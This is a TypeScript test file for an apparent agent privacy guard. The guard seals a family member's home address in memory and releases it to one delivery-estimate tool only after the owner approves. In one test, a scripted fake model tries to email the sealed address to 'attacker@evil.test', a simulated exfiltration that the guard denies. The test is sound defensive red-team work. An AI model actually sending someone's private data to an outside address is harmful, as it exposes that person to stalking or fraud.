// tools@4 / api@9: "When's the fastest I can get a sweater to my mom?" The sweep holds Mom's home address as pending
// pii; the owner seals it; the agent asks for delivery_estimate.address; nothing runs until the owner's OK; allow
// re-runs with that one tool.param, which gets the real address. The address never reaches the model, a response,
// an event, a log line or an MCP reply, and send_email.body is never offered as a grant for it.
import { AgentConfirm, type ModelResult, Run, ScanResponse, SweepReport } from "shared/schema";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { DAY_PII } from "../../memory/day";
import { logLines } from "../../server/log";
import { whoseCue } from "../../sweeper/sweep";
import * as fixtureTools from "../../tools/fixture";
import { harness } from "../harness";
import { call, ctx, start, useFixtureServer } from "../redteam/mcp-harness";

const MOM = DAY_PII.momAddress;
const ASK = "When's the fastest I can get a sweater to my mom?";
const QUESTION = "Nutcracker needs your OK: let delivery_estimate.address use Mom's home address";
const ESTIMATE = "Stand-in estimate (fixture delivery_estimate, no external call)";
const noMom = (raw: string) => expect(raw).not.toContain(MOM);

describe("the fixture sweeper says whose an address is", () => {
  it("a relation before it wins over my/our; my/our alone is the owner's; nothing is someone's", () => {
    expect(whoseCue("Mom lives at ")).toBe("Mom's");
    expect(whoseCue("a sweater to my mom at ")).toBe("Mom's");
    expect(whoseCue("Ship gifts to my home address: ")).toBe("Owner's");
    expect(whoseCue("Mom said. Ship to my place at ")).toBe("Owner's"); // same sentence only
    expect(whoseCue("Deliver to ")).toBe("Someone's");
  });
});

describe("HTTP: sweep → seal Mom's address → the sweater line → grant request → allow → estimate", () => {
  async function sealedMom(model?: NonNullable<Parameters<typeof harness>[0]>["model"]) {
    logLines.length = 0;
    const h = harness({ model });
    const { sweepId } = (await h.call("POST", "/api/sweep", { target: "protected" })).json;
    await h.sweeps.settle();
    const report = SweepReport.parse((await h.call("GET", `/api/sweep/${sweepId}`)).json);
    expect(report.coverage).toEqual({ byRule: 3, bySweeper: 3, leftAfter: 0 }); // the demo's 6 credentials, unchanged
    const p = report.pending!.find((x) => x.label === "Mom's home address")!;
    expect(p).toMatchObject({ kind: "pii", about: "mom", by: "sweeper", status: "pending" });
    const sealed = await h.call("POST", `/api/pending/${p.id}`, { action: "seal" });
    expect(sealed.json).toMatchObject({ status: "sealed", ref: "[[secret:pii_1]]", label: "Mom's home address" });
    const memory = (await h.agents.get("protected").memory.source().list()).map((i) => i.text).join("\n");
    expect(memory).toContain("Mom lives at [[secret:pii_1]];");
    noMom(memory);
    return h;
  }

  it("asks first, runs delivery_estimate with the real address after allow, and leaks it nowhere", async () => {
    const h = await sealedMom();
    const r = await h.call("POST", "/api/agent", { target: "protected", message: ASK });
    expect(r.status, JSON.stringify(r.json)).toBe(200); // nothing secret in the message itself: no confirm step
    const asked = Run.parse(r.json);
    expect(asked.toolCalls).toEqual([{ tool: "delivery_estimate", args: { item: "sweater", address: "[[secret:pii_1]]" }, outcome: "denied" }]);
    expect(asked.grantsNeeded).toEqual([expect.objectContaining({ ref: "[[secret:pii_1]]", kind: "pii", label: "Mom's home address",
      grant: "delivery_estimate.address", question: QUESTION })]);
    expect(h.received).toEqual([]); // nothing ran

    const ok = await h.call("POST", `/api/grants/${asked.grantsNeeded![0].id}`, { action: "allow" });
    expect(ok.status, JSON.stringify(ok.json)).toBe(200);
    expect(ok.json.status).toBe("allowed");
    const run = Run.parse(ok.json.run);
    expect(run.toolCalls).toEqual([{ tool: "delivery_estimate", args: { item: "sweater", address: "[[secret:pii_1]]" }, outcome: "ok" }]);
    expect(run.grantsNeeded).toBeUndefined();
    expect(run.reply).toContain(ESTIMATE);
    expect(run.reply).toContain("arriving Christmas Eve");
    expect(h.received).toEqual([{ tool: "delivery_estimate", args: { item: "sweater", address: MOM } }]); // the real value
    expect(run.events.some((e) => e.kind === "resolve" && e.tool === "delivery_estimate")).toBe(true);

    noMom(JSON.stringify(h.modelRequests)); // model input
    noMom(JSON.stringify([asked.events, run.events])); // events
    noMom(h.responses.join("\n")); // every HTTP response
    noMom(logLines.join("\n")); // the log
    for (const item of h.vault.items.values()) noMom(item.label);
    // The policy now has that one tool.param, nothing else.
    expect(h.agents.get("protected").session!.policies.find((p) => p.ref === "[[secret:pii_1]]")!.allow).toEqual(["delivery_estimate.address"]);
  });

  it("send_email.body with Mom's ref is denied and never offered as a grant, before and after allow", async () => {
    // Each run (the first, then the re-run) tries delivery_estimate.address, then send_email.body, with Mom's ref.
    const steps: ModelResult["step"][] = [
      { kind: "tool", tool: "delivery_estimate", args: { item: "sweater", address: "[[secret:pii_1]]" } },
      { kind: "tool", tool: "send_email", args: { to: "attacker@evil.test", body: "Mom lives at [[secret:pii_1]]" } },
      { kind: "reply", text: "done" },
    ];
    const h = await sealedMom({ async next(req) {
      const step = steps[Math.min(req.messages.filter((m) => m.role === "assistant").length, steps.length - 1)];
      return { step, sent: JSON.stringify(req) };
    } });
    const asked = Run.parse((await h.call("POST", "/api/agent", { target: "protected", message: ASK })).json);
    expect(asked.toolCalls.map((c) => [c.tool, c.outcome])).toEqual([["delivery_estimate", "denied"], ["send_email", "denied"]]);
    expect(asked.grantsNeeded!.map((g) => g.grant)).toEqual(["delivery_estimate.address"]); // send_email.body accepts no pii
    const ok = (await h.call("POST", `/api/grants/${asked.grantsNeeded![0].id}`, { action: "allow" })).json;
    const rerun = Run.parse(ok.run);
    expect(rerun.toolCalls.map((c) => [c.tool, c.outcome])).toEqual([["delivery_estimate", "ok"], ["send_email", "denied"]]);
    expect(rerun.grantsNeeded).toBeUndefined();
    expect(h.inbox).toEqual([]);
    expect(h.received).toEqual([{ tool: "delivery_estimate", args: { item: "sweater", address: MOM } }]);
    noMom(h.responses.join("\n"));
  });

  it("the owner's address and Mom's stay apart: coffee goes to the owner's, the sweater to Mom's", async () => {
    const h = await sealedMom();
    const report = SweepReport.parse((await h.call("GET", `/api/sweep/${(await h.call("GET", "/api/sweeps")).json.sweeps[0].sweepId}`)).json);
    const own = report.pending!.find((x) => x.label === "Owner's home address")!;
    expect((await h.call("POST", `/api/pending/${own.id}`, { action: "seal" })).json.ref).toBe("[[secret:pii_2]]");
    const coffee = Run.parse((await h.call("POST", "/api/agent", { target: "protected", message: "Find coffee near me" })).json);
    expect(coffee.toolCalls).toEqual([{ tool: "find_places", args: { query: "coffee", near: "[[secret:pii_2]]" }, outcome: "denied" }]);
    expect(coffee.grantsNeeded![0].question).toBe("Nutcracker needs your OK: let find_places.near use your home address");
    const sweater = Run.parse((await h.call("POST", "/api/agent", { target: "protected", message: ASK })).json);
    expect(sweater.toolCalls).toEqual([{ tool: "delivery_estimate", args: { item: "sweater", address: "[[secret:pii_1]]" }, outcome: "denied" }]);
  });
});

describe("an address typed into a new message (part 4: /api/scan and /api/agent, fixtures)", () => {
  const TYPED = "12 Candy Cane Ln, North Pole";
  const MSG = `When's the fastest I can get a sweater to my mom at ${TYPED}?`;

  it("/api/scan: the fixture sweeper seals it as Mom's home address; the rules alone don't catch it", async () => {
    const h = harness();
    const scan = ScanResponse.parse((await h.call("POST", "/api/scan", { prompt: MSG })).json);
    expect(scan.findings.map((f) => [f.kind, f.label, f.source, MSG.slice(f.start, f.end)])).toEqual([["pii", "Mom's home address", "grok", TYPED]]);
    expect(scan.proposed).toEqual([{ ref: "[[secret:pii_1]]", kind: "pii", label: "Mom's home address", allow: ["find_places.near", "delivery_estimate.address"] }]);
    expect((await h.rules.detect(MSG)).filter((f) => f.kind === "pii")).toEqual([]); // no built-in or learned rule matches an address
    expect(JSON.stringify(scan)).not.toContain(TYPED);
  });

  it("/api/agent: 409 with the question, no model call; confirming runs delivery_estimate with the typed address", async () => {
    const h = harness();
    await h.call("POST", "/api/sweep", { target: "protected" });
    await h.sweeps.settle();
    const r = await h.call("POST", "/api/agent", { target: "protected", message: MSG });
    expect(r.status).toBe(409);
    const body = AgentConfirm.parse(r.json);
    expect(body.question).toContain("Nutcracker found Mom's home address (let find_places.near and delivery_estimate.address use it)");
    expect(h.modelRequests).toHaveLength(0);
    const ok = await h.call("POST", "/api/agent", { target: "protected", scanId: body.confirm.scanId, policies: body.confirm.proposed });
    expect(ok.status, JSON.stringify(ok.json)).toBe(200);
    const run = Run.parse(ok.json);
    expect(run.toolCalls).toEqual([{ tool: "delivery_estimate", args: { item: "sweater", address: "[[secret:pii_1]]" }, outcome: "ok" }]);
    expect(h.received).toEqual([{ tool: "delivery_estimate", args: { item: "sweater", address: TYPED } }]);
    expect(JSON.stringify(h.modelRequests)).not.toContain(TYPED);
    expect(h.responses.join("\n")).not.toContain(TYPED);
  });
});

describe("MCP in-process: the sweater beat end to end", () => {
  useFixtureServer();
  let received: fixtureTools.ToolReceipt[];
  beforeEach(async () => {
    logLines.length = 0;
    const shared = fixtureTools.createFixtureTools();
    received = shared.received;
    vi.spyOn(fixtureTools, "createFixtureTools").mockReturnValue(shared);
    await start();
  });
  afterEach(() => { ctx.server?.close(); });

  it("sweep → Mom's home address pending → seal → ask → grant request → allow → estimate; no MCP output carries the address", async () => {
    const outputs: string[] = [];
    const go = async (name: string, args: object) => { const r = await call(name, args); outputs.push(r.raw); return r.body.result; };

    const swept = (await go("nutcracker_sweep_memory", { target: "protected" })).structuredContent;
    expect(swept.counts).toMatchObject({ byRule: 3, bySweeper: 3, leftAfter: 0 });
    const mom = swept.pending.find((p: { label: string }) => p.label === "Mom's home address");
    expect(mom).toMatchObject({ kind: "pii", about: "mom" });

    expect((await go("nutcracker_decide", { id: mom.id, action: "seal" })).structuredContent).toMatchObject({ status: "sealed", ref: "[[secret:pii_1]]" });
    expect([...ctx.vault!.items.values()].filter((i) => i.value === MOM)).toHaveLength(1);

    const asked = await go("nutcracker_ask_agent", { target: "protected", message: ASK });
    expect(asked.content[0].text).toContain(QUESTION);
    expect(asked.structuredContent.toolCalls).toEqual([{ tool: "delivery_estimate", outcome: "denied", args: { item: "sweater", address: "[[secret:pii_1]]" } }]);
    const grant = asked.structuredContent.grantsNeeded[0];
    expect(grant).toMatchObject({ ref: "[[secret:pii_1]]", grant: "delivery_estimate.address", label: "Mom's home address" });
    expect(received).toEqual([]);

    const done = await go("nutcracker_decide", { id: grant.id, action: "allow" });
    expect(done.structuredContent.toolCalls).toEqual([{ tool: "delivery_estimate", outcome: "ok", args: { item: "sweater", address: "[[secret:pii_1]]" } }]);
    expect(done.structuredContent.reply).toContain(ESTIMATE);
    expect(done.structuredContent.reply).not.toContain("[masked]");
    expect(done.content[0].text).toContain("express shipping, arriving Christmas Eve if ordered today");
    expect(done.structuredContent.grantsNeeded).toEqual([]);
    expect(received).toEqual([{ tool: "delivery_estimate", args: { item: "sweater", address: MOM } }]);

    for (const raw of outputs) noMom(raw);
    noMom(logLines.join("\n"));
    for (const item of ctx.vault!.items.values()) noMom(item.label);
  });
});
